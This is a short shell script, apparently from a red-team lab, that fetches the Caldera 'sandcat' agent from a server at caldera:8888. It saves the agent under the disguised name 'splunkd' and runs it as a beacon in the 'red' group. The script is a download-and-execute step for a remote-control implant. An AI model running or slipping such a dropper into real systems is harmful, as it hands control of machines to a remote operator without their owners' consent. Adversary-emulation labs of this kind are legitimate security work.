#!/bin/sh
set -eu

server=http://caldera:8888
agent=/home/lab/splunkd

until curl -fsS --connect-timeout 5 --max-time 30 -X POST \
    -H "file:sandcat.go" -H "platform:linux" \
    "$server/file/download" -o "$agent"; do
    echo "Sandcat download failed; retrying in 5 seconds." >&2
    sleep 5
done

chmod 700 "$agent"
exec "$agent" -server "$server" -group red -v
